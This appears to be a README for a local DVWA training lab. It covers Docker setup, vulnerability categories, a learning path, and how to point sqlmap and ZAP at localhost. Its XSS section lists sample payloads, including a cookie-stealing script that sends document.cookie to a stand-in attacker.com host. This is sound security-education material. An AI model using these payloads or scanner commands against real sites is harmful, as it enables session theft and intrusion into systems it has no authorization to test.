# 🎯 DVWA - Damn Vulnerable Web Application

[![Educational Purpose](https://img.shields.io/badge/Purpose-Educational-blue.svg)](../../../README.md)
[![OWASP](https://img.shields.io/badge/Framework-OWASP-red.svg)](https://owasp.org/)
[![PHP](https://img.shields.io/badge/Language-PHP-777BB4.svg)](https://php.net/)

## 🎓 **Educational Lab Description**

DVWA is a PHP/MySQL web application that contains various vulnerabilities. Its main goals are to be an aid for security professionals to test their skills and tools in a legal environment, help web developers better understand the processes of securing web applications, and aid teachers/students to teach/learn web application security in a classroom environment.

## 🚨 **SECURITY WARNING**

> **⚠️ NEVER deploy DVWA on a production server or any system connected to the internet!**
> 
> This application is **INTENTIONALLY VULNERABLE** and designed for educational purposes only.

## 🛠️ **Quick Deployment**

### **Using Docker Compose:**
```bash
# Navigate to DVWA directory
cd Labs/web-security/dvwa

# Deploy DVWA container
docker-compose up -d

# Access DVWA
# URL: http://localhost:8080
# Default credentials: admin/password
```

### **Docker Compose Configuration:**
```yaml
version: '3.8'
services:
  dvwa:
    image: vulnerables/web-dvwa:latest
    ports:
      - "127.0.0.1:8080:80"  # Localhost only for security
    environment:
      - MYSQL_ROOT_PASSWORD=dvwa
      - MYSQL_DATABASE=dvwa
      - MYSQL_USER=dvwa
      - MYSQL_PASSWORD=p@ssw0rd
    networks:
      - dvwa-network
    volumes:
      - dvwa-data:/var/lib/mysql

networks:
  dvwa-network:
    driver: bridge
    internal: true  # No external connectivity

volumes:
  dvwa-data:
```

## 📚 **Vulnerability Categories**

### **🔍 SQL Injection**
Practice SQL injection attacks in different contexts:
- **GET-based** SQL injection
- **POST-based** SQL injection  
- **Blind SQL** injection techniques
- **Time-based** blind SQL injection

**Learning Objectives:**
- Understand different types of SQL injection
- Learn to identify vulnerable parameters
- Practice manual and automated exploitation
- Understand impact and remediation

### **🎭 Cross-Site Scripting (XSS)**
Three types of XSS vulnerabilities:
- **Reflected XSS** - Input immediately returned
- **Stored XSS** - Persistent malicious payloads
- **DOM XSS** - Client-side script vulnerabilities

**Common Payloads:**
```javascript
// Basic XSS test
<script>alert('XSS')</script>

// Cookie stealing
<script>document.location='http://attacker.com/cookie.php?c='+document.cookie</script>

// DOM manipulation
<script>document.body.innerHTML = 'Hacked!'</script>
```

### **🔐 Cross-Site Request Forgery (CSRF)**
Understanding CSRF attack vectors:
- **GET-based** CSRF attacks
- **POST-based** CSRF attacks
- **Token bypass** techniques

### **📁 File Upload Vulnerabilities**
File upload security testing:
- **Unrestricted file upload**
- **File type bypass** techniques
- **Path traversal** in uploads
- **Server-side execution** of uploads

### **💉 Command Injection**
OS command injection scenarios:
- **Direct command** injection
- **Blind command** injection
- **Time-based** detection methods

### **📂 File Inclusion**
Local and remote file inclusion:
- **Local File Inclusion (LFI)**
- **Remote File Inclusion (RFI)**
- **Path traversal** attacks

## 🎯 **Security Levels**

DVWA provides four security levels for progressive learning:

### **🟢 Low Security**
- Minimal or no input validation
- Basic vulnerabilities easily exploitable
- Perfect for beginners

### **🟡 Medium Security**
- Some input validation implemented
- Basic filtering mechanisms
- Requires bypass techniques

### **🔴 High Security**
- Advanced input validation
- Multiple protection layers
- Challenges experienced testers

### **⚫ Impossible Security**
- Properly secured implementations
- Shows correct security practices
- Reference for secure coding

## 📖 **Learning Path**

### **Week 1: Basics**
1. Setup DVWA in isolated environment
2. Explore application functionality
3. Start with **Low security** level
4. Focus on **SQL Injection** module

### **Week 2: XSS Mastery**
1. Learn **Reflected XSS** identification
2. Practice **Stored XSS** exploitation
3. Understand **DOM XSS** mechanics
4. Progress to **Medium security**

### **Week 3: Advanced Attacks**
1. Master **CSRF** attack techniques
2. Explore **File Upload** vulnerabilities
3. Practice **Command Injection**
4. Attempt **High security** level

### **Week 4: Comprehensive Testing**
1. Combine multiple vulnerabilities
2. Practice **File Inclusion** attacks
3. Develop custom payloads
4. Document findings professionally

## 🔧 **Testing Tools Integration**

### **Burp Suite Configuration:**
```
1. Configure browser proxy: 127.0.0.1:8080
2. Set Burp Suite proxy: 127.0.0.1:8081
3. Add DVWA to scope
4. Enable automatic scanning
```

### **SQLMap Integration:**
```bash
# Basic SQL injection testing
sqlmap -u "http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit" --cookie="PHPSESSID=abc123; security=low"

# Advanced testing with forms
sqlmap -u "http://localhost:8080/vulnerabilities/sqli/" --data="id=1&Submit=Submit" --cookie="PHPSESSID=abc123"
```

### **OWASP ZAP Testing:**
```bash
# Automated scanning
zap-baseline.py -t http://localhost:8080

# Spider and active scan
zap-cli start
zap-cli spider http://localhost:8080
zap-cli active-scan http://localhost:8080
```

## 📊 **Progress Tracking**

### **Vulnerability Checklist:**
```
SQL Injection:
[ ] Low level - Basic injection
[ ] Medium level - Bypass basic filtering
[ ] High level - Advanced bypass techniques

Cross-Site Scripting:
[ ] Reflected XSS - All security levels
[ ] Stored XSS - Persistent payload injection
[ ] DOM XSS - Client-side exploitation

CSRF:
[ ] GET-based CSRF attack
[ ] POST-based CSRF attack
[ ] Token analysis and bypass

File Upload:
[ ] Unrestricted upload exploitation
[ ] File type validation bypass
[ ] Path traversal in uploads

Command Injection:
[ ] Direct command execution
[ ] Blind injection techniques
[ ] Output extraction methods

File Inclusion:
[ ] Local file inclusion (LFI)
[ ] Remote file inclusion (RFI)
[ ] Path traversal attacks
```

## 📞 **Support & Resources**

### **Official Resources:**
- 📚 **DVWA Official**: https://github.com/digininja/DVWA
- 🎓 **Documentation**: Comprehensive vulnerability guides
- 🤝 **Community**: Active support community

### **Additional Learning:**
- 🏆 **OWASP WebGoat** - Complementary training
- 🎯 **PortSwigger Academy** - Advanced web security
- 🛡️ **Web Security Academy** - Interactive learning

---

> **Remember**: DVWA is your playground for learning web application security. Take your time, experiment safely, and always document your findings for future reference.

**Practice Safe, Learn Deep, Secure Better! 🎯**